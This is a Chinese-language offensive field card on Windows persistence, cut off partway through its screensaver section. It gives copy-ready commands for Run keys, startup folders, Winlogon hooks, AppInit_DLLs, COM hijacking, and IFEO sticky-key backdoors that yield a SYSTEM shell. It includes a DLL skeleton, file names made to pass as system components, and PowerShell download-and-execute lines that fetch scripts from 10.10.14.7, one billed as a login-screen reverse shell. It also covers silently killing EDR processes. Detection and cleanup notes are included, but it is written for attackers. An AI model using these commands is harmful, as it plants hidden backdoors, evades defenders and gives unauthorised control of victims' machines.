# PERSISTENCE-WIN-LINUX — Windows / Linux 持久化作战卡

> **本卡定位**：拿到执行权限之后的落地层。每一条都是"写完就能用"的原语，不是概念介绍：给权限门槛、触发时机、可复制的命令/配置、检测点（事件ID/注册表路径/文件路径/命令行特征）、清理命令五件套。
> **本卡定位**：按层组织（Windows 用户层 → 服务/任务层 → 内核/引导层 → Linux → 跨平台 → 隐藏加固），层内按"触发链深度"从浅到深排列，层末给出该层最隐蔽的 1 种并说明理由。
> **本卡定位**：一条原则贯穿全卡——持久化不是"写一个自启动"，是"写一条**不依赖原始漏洞**、重启/改密/补丁后仍在、且清理时能被自己完整拆掉"的访问通道。每条手段末尾的清理命令就是给自己留的退路。

---

## 一、Windows 用户层（8 种）

用户层共性：绝大多数只需当前用户权限（HKCU 系），不需要管理员；触发点集中在登录/进程加载/Shell 初始化三个阶段；检测依赖注册表基线比对 + 进程父子链异常，而不是杀软签名。

### 1. Run / RunOnce（HKCU / HKLM 四位置）

**写入位置（4 个主位置 + 2 个 32 位视图）**

| # | 注册表路径 | 权限 | 视图 |
|---|---|---|---|
| 1 | `HKCU\Software\Microsoft\Windows\CurrentVersion\Run` | 当前用户 | 64/32 同键 |
| 2 | `HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce` | 当前用户 | 64/32 同键 |
| 3 | `HKLM\Software\Microsoft\Windows\CurrentVersion\Run` | Administrators / SYSTEM | 64 位 |
| 4 | `HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce` | Administrators / SYSTEM | 64 位 |
| 5 | `HKLM\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Run` | Administrators / SYSTEM | 32 位进程读这一份 |
| 6 | `HKLM\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\RunOnce` | Administrators / SYSTEM | 32 位进程读这一份 |

**触发时机**：`Run` 在用户登录后由 `explorer.exe` 通过 `HKCU/HKLM` 枚举启动（每个用户登录一次启动一次，多用户各启动一次）；`RunOnce` 只跑一次，跑完该值被删除，`RunOnce` 还支持前缀语义：
- `!` 前缀 = 同步执行完再继续（`!C:\x.exe`）
- `*` 前缀 = 即使失败也删除该值（`*C:\x.exe`）
- 值名前加 `-` 表示延迟到登录完成后（Win7 及更早语义，新版仍兼容）

**完整写入命令**

```bat
:: HKCU Run（普通用户，最常用）
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsDriverHost" /t REG_SZ /d "C:\ProgramData\Microsoft\DriverStore\wdh.exe" /f

:: HKCU RunOnce，同步执行 + 失败即删
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce" /v "WinUpdate" /t REG_SZ /d "!C:\ProgramData\Microsoft\DriverStore\wu.exe" /f

:: HKLM Run（需管理员提权后的 cmd）
reg add "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsDriverHost" /t REG_SZ /d "C:\ProgramData\Microsoft\DriverStore\wdh.exe" /f

:: 32 位视图（32 位 explorer 只读这里）
reg add "HKLM\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Run" /v "WindowsDriverHost" /t REG_SZ /d "C:\ProgramData\Microsoft\DriverStore\wdh32.exe" /f
```

带参数/隐藏窗口的写法（`reg add` 里 `\` 需转义，`"` 需 `\"`）：

```bat
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WinAudioSvc" /t REG_SZ /d "powershell.exe -nop -w hidden -ep bypass -c \"IEX (New-Object Net.WebClient).DownloadString('http://10.10.14.7/a.ps1')\"" /f
```

PowerShell 等价写法（避免命令行引号地狱，推荐）：

```powershell
$p = "C:\ProgramData\Microsoft\DriverStore\wdh.exe"
New-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "WindowsDriverHost" -Value $p -PropertyType String -Force
```

LNK 曲线落地（值指向 .lnk，规避"Run 项直接指向 exe"的规则）：
```powershell
$s = (New-Object -ComObject WScript.Shell).CreateShortcut("$env:APPDATA\Microsoft\wdh.lnk")
$s.TargetPath = "C:\Windows\System32\rundll32.exe"
$s.Arguments  = "C:\ProgramData\Microsoft\DriverStore\wdh.dll,Entry"
$s.WindowStyle = 7
$s.Save()
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsDriverHost" /t REG_SZ /d "%APPDATA%\Microsoft\wdh.lnk" /f
```

**检测点**
- 注册表路径：上述 6 个键的**全部值**（含默认值），对比基线；Autoruns 的 `Logon` 页签与 `reg query` 结果一致才可信。
- Sysmon EID 13（RegistryValueSet）/ EID 14（RegistryKeyAndValueRename），TargetObject 匹配 `\CurrentVersion\Run*`。
- Windows 安全日志 4657（需给键配置 SACL 才记），4656 手柄申请。
- 4688 进程创建：父进程 `explorer.exe`，子进程不在 `%SystemRoot%` 下，或子进程是 `powershell.exe -w hidden` / `rundll32.exe` 指向用户可写目录。
- 命令行特征：`reg add "...\CurrentVersion\Run"`、`New-ItemProperty -Path HKCU:\...\Run`。
- RunOnce 的强特征：**键值出现后立刻消失**——注册表审计里同一路径先 Set 后 Delete，配合 4688 出现新进程，是 RunOnce 的指纹。

**清理命令**

```bat
reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsDriverHost" /f
reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce" /v "WinUpdate" /f
reg delete "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsDriverHost" /f
reg delete "HKLM\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Run" /v "WindowsDriverHost" /f
del /f /q "C:\ProgramData\Microsoft\DriverStore\wdh.exe" "%APPDATA%\Microsoft\wdh.lnk"
```

```powershell
Remove-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "WindowsDriverHost" -Force -ErrorAction SilentlyContinue
```

---

### 2. 启动文件夹（Startup / Common Startup）

**路径（两个，含 shell 变量展开）**

```
当前用户：%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup
          （= C:\Users\<USER>\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup）
所有用户：%ProgramData%\Microsoft\Windows\Start Menu\Programs\Startup
          （= C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup）
```

`shell:startup` / `shell:common startup` 在"运行"框展开到上述两个目录。

**权限**：当前用户目录 = 普通用户可写；Common Startup = Administrators（默认 ACL 允许 Users 读取、不允许写入）。

**触发时机**：用户登录后由 explorer 枚举并启动目录内所有 `.lnk` / `.exe` / `.bat` / `.url`；Common Startup 对**每个**登录用户各执行一次。

**完整命令**

```bat
:: 用户级：直接丢 exe
copy /y "C:\temp\wdh.exe" "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\WindowsDriverHost.exe"

:: 用户级：丢 lnk（带隐藏窗口参数）
powershell -nop -c "$s=(New-Object -ComObject WScript.Shell).CreateShortcut(\"$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup\WinUpdate.lnk\"); $s.TargetPath='C:\Windows\System32\cmd.exe'; $s.Arguments='/c start /min C:\ProgramData\wdh.exe'; $s.WindowStyle=7; $s.Save()"

:: 机器级（管理员）
copy /y "C:\temp\wdh.exe" "%ProgramData%\Microsoft\Windows\Start Menu\Programs\Startup\WindowsDriverHost.exe"

:: 查目录内容
dir /a "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup"
dir /a "%ProgramData%\Microsoft\Windows\Start Menu\Programs\Startup"
```

用 `.url` 落地（指向 UNC 或 http，免写 exe）：
```bat
echo [InternetShortcut] > "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\WinUpdate.url"
echo URL=file:///C:/ProgramData/Microsoft/wdh.exe >> "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\WinUpdate.url"
echo IconIndex=0 >> "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\WinUpdate.url"
```

**检测点**
- 文件路径：上述两个 Startup 目录的新增文件（含 `.lnk`/`.url`），Sysmon EID 11（FileCreate）TargetFilename 匹配 `\Start Menu\Programs\StartUp\`。
- 4688：父进程 `explorer.exe`，子进程路径在 `AppData\Roaming` 或 `ProgramData`；`.lnk` 启动链会出现 `explorer.exe → cmd.exe → 目标`。
- Defender ASR 规则 `Block executable files from running unless they meet a prevalence, age, or trusted list criterion` 专门打这条。
- 命令行特征：`copy ... "Start Menu\Programs\Startup"`、`WScript.Shell` + `CreateShortcut`。
- 触发器特征：Startup 目录里的 `.lnk` 其 TargetPath 指向 `cmd.exe`/`rundll32.exe`/`powershell.exe` 且 Arguments 非空——正常软件极少这么写。

**清理命令**

```bat
del /f /q "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\WindowsDriverHost.exe"
del /f /q "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\WinUpdate.lnk"
del /f /q "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\WinUpdate.url"
del /f /q "%ProgramData%\Microsoft\Windows\Start Menu\Programs\Startup\WindowsDriverHost.exe"
```

```powershell
Get-ChildItem "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup","$env:ProgramData\Microsoft\Windows\Start Menu\Programs\Startup" | Format-Table Name,Length,LastWriteTime
```

---

### 3. Winlogon：Shell / Userinit / Notify

**注册表路径（全部在 `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`）**

| 值名 | 默认值 | 类型 | 说明 |
|---|---|---|---|
| `Shell` | `explorer.exe` | REG_SZ | 登录后由 userinit 启动的外壳进程 |
| `Userinit` | `C:\Windows\system32\userinit.exe,` | REG_SZ | 登录脚本入口，**注意末尾逗号**，可追加多个 |
| `Notify\<name>\DllName` | — | REG_SZ | 通知包 DLL（`HKLM\...\Winlogon\Notify\<name>` 子键） |
| `Notify\<name>\Logon` / `Logoff` / `Startup` / `Shutdown` | — | REG_SZ | 导出函数名，winlogon 在这些时刻调用 |
| `Taskman` | — | REG_SZ | 被 `Ctrl+Alt+Del` 任务管理器按钮调用（老系统） |
| `GinaDLL` | — | REG_SZ | XP 时代凭证提供者，现代系统不加载但值仍可写 |

**权限**：`HKLM` 需 Administrators/SYSTEM（`Winlogon` 键默认 ACL 对 SYSTEM 完全控制、Administrators 完全控制）。

**触发时机**：`userinit.exe` 在**每个交互式登录**时执行，先跑 `Userinit` 值里的程序列表，再按 `Shell` 值启动外壳。`Notify` 的 DLL 由 `winlogon.exe` 在登录/注销/关机时 `LoadLibrary` 并调用导出函数——`winlogon.exe` 是 SYSTEM 进程，**DLL 直接在 SYSTEM 上下文执行**，这是这条链的价值。

**完整命令**

```bat
:: Shell 追加（保留 explorer.exe，逗号分隔，先启动自己的再启动外壳）
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Shell /t REG_SZ /d "C:\ProgramData\Microsoft\wdh.exe,explorer.exe" /f

:: Userinit 追加（必须保留 userinit.exe 和末尾逗号，否则登录界面卡死/黑屏）
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Userinit /t REG_SZ /d "C:\Windows\system32\userinit.exe,C:\ProgramData\Microsoft\wdh.exe," /f

:: Notify 通知包（DLL 需导出 Logon/Logoff 等函数）
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Notify\WdhNotify" /v DllName /t REG_SZ /d "C:\ProgramData\Microsoft\wdhnotify.dll" /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Notify\WdhNotify" /v Logon /t REG_SZ /d "WdhLogon" /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Notify\WdhNotify" /v Logoff /t REG_SZ /d "WdhLogoff" /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Notify\WdhNotify" /v Startup /t REG_SZ /d "WdhStartup" /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Notify\WdhNotify" /v Asynchronous /t REG_DWORD /d 1 /f
```

Notify DLL 最小骨架（导出名必须与注册表值一致）：

```c
// cl /LD wdhnotify.dll wdhnotify.c /link /DEF:wdhnotify.def
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID p) {
    if (r == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(h);
        WinExec("C:\\ProgramData\\Microsoft\\wdh.exe", SW_HIDE);   // 已在 SYSTEM 上下文
    }
    return TRUE;
}
void WINAPI WdhLogon(PWLX_NOTIFICATION_INFO p)   { /* ... */ }
void WINAPI WdhLogoff(PWLX_NOTIFICATION_INFO p)  { /* ... */ }
void WINAPI WdhStartup(PWLX_NOTIFICATION_INFO p) { /* ... */ }
```

```def
; wdhnotify.def
LIBRARY wdhnotify
EXPORTS
    WdhLogon
    WdhLogoff
    WdhStartup
```

**检测点**
- 注册表：`HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon` 的 `Shell`/`Userinit`/`Taskman`/`GinaDLL` 必须等于基线（`Shell=explorer.exe`，`Userinit=C:\Windows\system32\userinit.exe,`）；`Notify` 子键在现代 Windows 上**应当为空**，出现任何子键即高危。
- Sysmon EID 1：父进程 `winlogon.exe` 或 `userinit.exe` 创建了非 `explorer.exe`/非 `logonui` 相关子进程；`userinit.exe` 的子进程树里出现 `cmd.exe`/`powershell.exe`/用户目录 exe。
- Sysmon EID 7（ImageLoad）：`winlogon.exe` 加载了不在 `%SystemRoot%\System32` 的 DLL，且签名非微软。
- 4657 注册表值修改（配 SACL 后）；1102 日志清空（关联行为）。
- 命令行特征：`reg add "...\Winlogon" /v Shell`、`/v Userinit`。
- 行为特征：登录后立刻出现一个**无窗口、父进程为 winlogon/userinit** 的进程，且 `explorer.exe` 启动时间晚于该进程。

**清理命令**

```bat
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Shell /t REG_SZ /d "explorer.exe" /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Userinit /t REG_SZ /d "C:\Windows\system32\userinit.exe," /f
reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Notify\WdhNotify" /f
del /f /q "C:\ProgramData\Microsoft\wdhnotify.dll" "C:\ProgramData\Microsoft\wdh.exe"
```

---

### 4. AppInit_DLLs + LoadAppInit_DLLs

**注册表路径**

```
HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows
    AppInit_DLLs           REG_SZ     ; 逗号或空格分隔的 DLL 全路径列表
    LoadAppInit_DLLs       REG_DWORD  ; 1 = 启用
    RequireSignedAppInit_DLLs REG_DWORD ; 0 = 不要求签名
HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows NT\CurrentVersion\Windows   ; 32 位进程读这一份
```

**权限**：Administrators/SYSTEM。

**触发时机**：**每个加载 `user32.dll` 的进程**在 `DLL_PROCESS_ATTACH` 阶段按 `AppInit_DLLs` 列表 `LoadLibrary` 注入。命中面极广（explorer、notepad、浏览器、Office 全在内），但受两个现代限制：
1. Windows 8+ 对"immersive"/受保护进程（如开始菜单、UWP）不加载 AppInit；
2. Secure Boot 开启时 `RequireSignedAppInit_DLLs` 强制为 1，必须签名才能生效；`LoadAppInit_DLLs` 默认为 0，需显式改 1。

**完整命令**

```bat
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows" /v LoadAppInit_DLLs /t REG_DWORD /d 1 /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows" /v RequireSignedAppInit_DLLs /t REG_DWORD /d 0 /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows" /v AppInit_DLLs /t REG_SZ /d "C:\ProgramData\Microsoft\wdhinit.dll" /f

:: 32 位分支
reg add "HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows NT\CurrentVersion\Windows" /v LoadAppInit_DLLs /t REG_DWORD /d 1 /f
reg add "HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows NT\CurrentVersion\Windows" /v AppInit_DLLs /t REG_SZ /d "C:\ProgramData\Microsoft\wdhinit32.dll" /f

:: 验证
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows" /v AppInit_DLLs
```

**检测点**
- 注册表：`...\Windows\AppInit_DLLs` 非空即高危（现代系统默认空字符串）；`LoadAppInit_DLLs=1` 同上。
- Sysmon EID 7：`notepad.exe`/`calc.exe`/`explorer.exe` 等加载了 `C:\ProgramData\...` 路径的 DLL，签名缺失或非微软。
- 4688 + 模块枚举：`tasklist /m wdhinit.dll` 可一次列出所有被注入进程（排查时最快的一条）。
- Defender 检测项 `Behavior:Win32/AppInit`；Autoruns `AppInit DLLs` 页签。
- 命令行特征：`reg add "...\CurrentVersion\Windows" /v AppInit_DLLs`。
- 副作用特征：多个**互不相关**的进程出现同一模块加载失败/崩溃（DLL 加载错误弹窗 `The application was unable to start correctly (0xc0000142)`）。

**清理命令**

```bat
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows" /v AppInit_DLLs /t REG_SZ /d "" /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows" /v LoadAppInit_DLLs /t REG_DWORD /d 0 /f
reg add "HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows NT\CurrentVersion\Windows" /v AppInit_DLLs /t REG_SZ /d "" /f
reg add "HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows NT\CurrentVersion\Windows" /v LoadAppInit_DLLs /t REG_DWORD /d 0 /f
del /f /q "C:\ProgramData\Microsoft\wdhinit.dll" "C:\ProgramData\Microsoft\wdhinit32.dll"
```

---

### 5. IFEO 调试器劫持（sethc / utilman / osk / Magnify / Narrator）

**原理**：`Image File Execution Options` 的 `Debugger` 值会把目标程序的启动重定向为"用调试器启动"——系统实际执行 `Debugger` 指定的程序并把目标路径作为参数传入。把它指向 `cmd.exe`，在登录界面按 5 次 Shift（触发 `sethc.exe`）就得到 **SYSTEM 权限的 cmd**，无需登录。

**注册表路径**

```
HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe
    Debugger   REG_SZ  = C:\Windows\System32\cmd.exe
HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\utilman.exe     ; Win+U
HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\osk.exe        ; 屏幕键盘
HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\Magnify.exe    ; 放大镜
HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\Narrator.exe   ; 讲述人
HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\AtBroker.exe   ; 辅助功能代理
HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\DisplaySwitch.exe
HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\chkam05.exe    ; 部分机型摄像头辅助
```

**权限**：`HKLM\...\Image File Execution Options` 默认 ACL 为 Administrators 完全控制、SYSTEM 完全控制，普通用户不可写（需管理员）。

**触发时机**：不是自动触发——是**按需触发**：登录界面/已登录会话中按下对应热键（Shift×5 / Win+U / Win+Ctrl+Enter 等），系统以 **SYSTEM** 身份启动 `sethc.exe`，被 `Debugger` 重定向。属于"活体后门"而非自启动项，不占启动时间、不产生常驻进程。

**完整命令（cmd，管理员）**

```bat
:: 5 次 Shift → SYSTEM cmd（无窗口标题，需要 /k 保持不退出）
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe" /v Debugger /t REG_SZ /d "C:\Windows\System32\cmd.exe" /f

:: Win+U → SYSTEM cmd
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\utilman.exe" /v Debugger /t REG_SZ /d "C:\Windows\System32\cmd.exe" /f

:: 屏幕键盘
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\osk.exe" /v Debugger /t REG_SZ /d "C:\Windows\System32\cmd.exe" /f

:: 放大镜
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\Magnify.exe" /v Debugger /t REG_SZ /d "C:\Windows\System32\cmd.exe" /f

:: 讲述人
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\Narrator.exe" /v Debugger /t REG_SZ /d "C:\Windows\System32\cmd.exe" /f

:: 一次性把五个全挂上（for 循环）
for %e in (sethc.exe utilman.exe osk.exe Magnify.exe Narrator.exe) do @reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\%e" /v Debugger /t REG_SZ /d "C:\Windows\System32\cmd.exe" /f
```

带自动连线的版本（登录界面直接弹 SYSTEM 反向 shell，避免手打）：

```bat
for %e in (sethc.exe utilman.exe osk.exe Magnify.exe Narrator.exe) do @reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\%e" /v Debugger /t REG_SZ /d "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -nop -w hidden -c \"IEX(New-Object Net.WebClient).DownloadString('http://10.10.14.7/s.ps1')\"" /f
```

`GlobalFlag` 静默退出（让目标程序"消失"而不报错，常用于干掉 EDR 组件，也可用于把 utilman 变成"无痕"入口）：

```bat
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\Tracert.exe" /v GlobalFlag /t REG_SZ /d 0x00000200 /f
:: 0x200 = FLG_HEAP_ENABLE_TAIL_CHECK 组合；更可靠的是 0x00000100 (FLG_HEAP_ENABLE_TAIL_CHECK 单项) 配合 SilentProcessExit
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\SilentProcessExit\Tracert.exe" /v MonitorProcess /t REG_SZ /d "C:\ProgramData\Microsoft\wdh.exe" /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\SilentProcessExit\Tracert.exe" /v ReportingMode /t REG_DWORD /d 1 /f
```

**检测点**
- 注册表：`HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\*` 下任何 `Debugger` 值；`...\SilentProcessExit\*` 子键。
- 关键异常：系统辅助程序（sethc/utilman/osk/Magnify/Narrator/AtBroker）在 IFEO 下**不该有任何值**，出现即高危。
- Sysmon EID 1：`sethc.exe` / `utilman.exe` 作为父进程创建 `cmd.exe`/`powershell.exe`；更罕见的是**父进程为 `winlogon.exe` 或会话 0 里出现 cmd.exe**。
- 4688：`cmd.exe` 的命令行父进程为 `sethc.exe`，且当前无交互登录（Security 4624 里 logon type 2/10 缺失）。
- 行为特征：登录界面按 5 次 Shift 后出现 cmd 窗口；`whoami` 输出 `nt authority\system` 但 `query user` 显示无人登录。
- 命令行特征：`reg add "...\Image File Execution Options\sethc.exe" /v Debugger`。
- 事件ID：Sysmon 12/13（注册表键创建/设值），TargetObject 含 `Image File Execution Options`。

**清理命令**

```bat
for %e in (sethc.exe utilman.exe osk.exe Magnify.exe Narrator.exe AtBroker.exe DisplaySwitch.exe) do @reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\%e" /v Debugger /f
reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\Tracert.exe" /v GlobalFlag /f
reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\SilentProcessExit\Tracert.exe" /f
```

```powershell
Get-ChildItem "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options" |
  ForEach-Object { $d = (Get-ItemProperty $_.PSPath -Name Debugger -ErrorAction SilentlyContinue).Debugger
                   if ($d) { "$($_.PSChildName) -> $d" } }
```

---

### 6. COM 劫持（HKCU\Software\Classes\CLSID\{...}\InprocServer32）

**原理**：COM 解析 CLSID 时按 `HKCU\Software\Classes\CLSID` → `HKLM\Software\Classes\CLSID` 顺序查找，**HKCU 优先**。劫持一个被 explorer.exe / 任务栏 / Shell 扩展加载的 CLSID，把 `InprocServer32` 指向自己的 DLL，无需管理员权限，登录即由 explorer 加载。

**注册表路径**

```
HKCU\Software\Classes\CLSID\{<CLSID>}\InprocServer32
    (默认值)      REG_SZ  = C:\Users\<USER>\AppData\Roaming\Microsoft\wdh.dll
    ThreadingModel REG_SZ = Both
HKCU\Software\Classes\CLSID\{<CLSID>}\InprocServer32 下的 LoadWithoutCOM（REG_SZ，空串）可让 DLL 在无 COM 调用时也被加载
HKCU\Software\Classes\CLSID\{<CLSID>}\TreatAs         ; 重定向到另一个 CLSID
HKCU\Software\Classes\CLSID\{<CLSID>}\InprocHandler32
```

**可直接用的实例 CLSID（被 explorer/任务栏常驻加载）**

| CLSID | 组件 | 加载者 |
|---|---|---|
| `{b5f8350b-0548-48b1-a6ee-88bd00b4a5e7}` | CAccPropServicesClass（辅助功能属性服务） | explorer.exe、多个 shell 组件 |
| `{BCDE0395-E52F-467C-8E3D-C4579291692E}` | MMDeviceEnumerator（音频设备枚举） | explorer.exe、音频栈 |
| `{3E68D4BD-7135-4D10-8018-9FB6D9F33FA1}` | 输入法/文本服务常用宿主 | explorer.exe |
| `{0002DF01-0000-0000-C000-000000000046}` | Internet Explorer / WebBrowser 控件（被大量程序 CoCreate） | 多宿主 |
| `{9BA05972-F6A8-11CF-A442-00A0C90A8F39}` | ShellWindows（资源管理器窗口集合） | explorer.exe |
| `{D4B0A7B0-...}`（占位）| — | 建议先用 `reg query` 找 HKLM 下存在但 HKCU 缺失的 CLSID |

**权限**：`HKCU\Software\Classes` 当前用户完全控制——**这是本层唯一完全不需要管理员的"代码进 explorer"路径**。

**触发时机**：登录后 explorer.exe 初始化 Shell 时 `CoCreateInstance` 命中被劫持的 CLSID；或任一程序加载该组件时。`LoadWithoutCOM` 会让 DLL 在 shell 启动阶段就被 `LoadLibrary`，不依赖实际 COM 调用。

**完整命令**

```bat
:: 1) 放 DLL 到用户可写且"看起来正常"的目录
mkdir "%APPDATA%\Microsoft\Windows\Themes\Cache" 2>nul
copy /y C:\temp\wdh.dll "%APPDATA%\Microsoft\Windows\Themes\Cache\wdh.dll"

:: 2) 劫持 CLSID（HKCU 优先，无需管理员）
reg add "HKCU\Software\Classes\CLSID\{b5f8350b-0548-48b1-a6ee-88bd00b4a5e7}\InprocServer32" /ve /t REG_SZ /d "%APPDATA%\Microsoft\Windows\Themes\Cache\wdh.dll" /f
reg add "HKCU\Software\Classes\CLSID\{b5f8350b-0548-48b1-a6ee-88bd00b4a5e7}\InprocServer32" /v ThreadingModel /t REG_SZ /d "Both" /f

:: 3) 强制在 shell 启动时加载（不需要 COM 调用）
reg add "HKCU\Software\Classes\CLSID\{b5f8350b-0548-48b1-a6ee-88bd00b4a5e7}\InprocServer32" /v LoadWithoutCOM /t REG_SZ /d "" /f

:: 4) 备用：TreatAs 重定向（把一个"确实会被调用"的 CLSID 转到我们的）
reg add "HKCU\Software\Classes\CLSID\{BCDE0395-E52F-467C-8E3D-C4579291692E}\TreatAs" /ve /t REG_SZ /d "{b5f8350b-0548-48b1-a6ee-88bd00b4a5e7}" /f

:: 5) 验证
reg query "HKCU\Software\Classes\CLSID\{b5f8350b-0548-48b1-a6ee-88bd00b4a5e7}" /s
```

PowerShell 批量找"HKLM 有、HKCU 没有、且指向 shell 扩展"的 CLSID（选目标）：

```powershell
$hk = Get-ChildItem "HKLM:\Software\Classes\CLSID" -ErrorAction SilentlyContinue
$hu = (Get-ChildItem "HKCU:\Software\Classes\CLSID" -ErrorAction SilentlyContinue).PSChildName
$hk | Where-Object { $_.PSChildName -notin $hu -and (Test-Path "$($_.PSPath)\InprocServer32") } |
  ForEach-Object { $p = (Get-ItemProperty "$($_.PSPath)\InprocServer32" -ErrorAction SilentlyContinue)."(default)"
                   if ($p) { [pscustomobject]@{CLSID=$_.PSChildName; DLL=$p} } } | Format-Table -Auto
```

**检测点**
- 注册表：`HKCU\Software\Classes\CLSID\*` 下存在**HKLM 无对应项**的 CLSID（纯新增 CLSID 常被 EDR 判为可疑），或 HKCU 覆盖了 HKLM 已有 CLSID 的 `InprocServer32`。
- Sysmon EID 7：`explorer.exe` 加载 `%APPDATA%` / `%LOCALAPPDATA%` / `%ProgramData%` 下的 DLL，签名缺失。
- Sysmon EID 12/13：TargetObject 含 `\Software\Classes\CLSID\` 且含 `InprocServer32`。
- 4688/模块枚举：`tasklist /m wdh.dll` 命中 explorer 及其他宿主。
- Autoruns `Explorer` 页签 + `HijackThis` 式 CLSID 检查（HKCU 覆盖）。
- 行为特征：explorer.exe 启动后立即出现到未知 IP 的 443 连接；explorer 进程模块列表里出现非微软签名 DLL。
- 命令行特征：`reg add "HKCU\Software\Classes\CLSID`。

**清理命令**

```bat
reg delete "HKCU\Software\Classes\CLSID\{b5f8350b-0548-48b1-a6ee-88bd00b4a5e7}" /f
reg delete "HKCU\Software\Classes\CLSID\{BCDE0395-E52F-467C-8E3D-C4579291692E}" /f
del /f /q "%APPDATA%\Microsoft\Windows\Themes\Cache\wdh.dll"
taskkill /f /im explorer.exe & start explorer.exe
```

---

### 7. 屏幕保护程序（SCRNSAVE.EXE）

**注册表路径**

```
HKCU\Control Panel\Desktop
    SCRNSAVE.EXE       REG_SZ     ; 完整路径，必须以 .scr 结尾
    ScreenSaveActive   REG_SZ     ; "1"
    ScreenSaveTimeOut  REG_SZ     ; 秒，最小生效值 60
    ScreenSaverIsSecure REG_SZ    ; "0" 表示恢复不需要密码（更快拿到桌面）
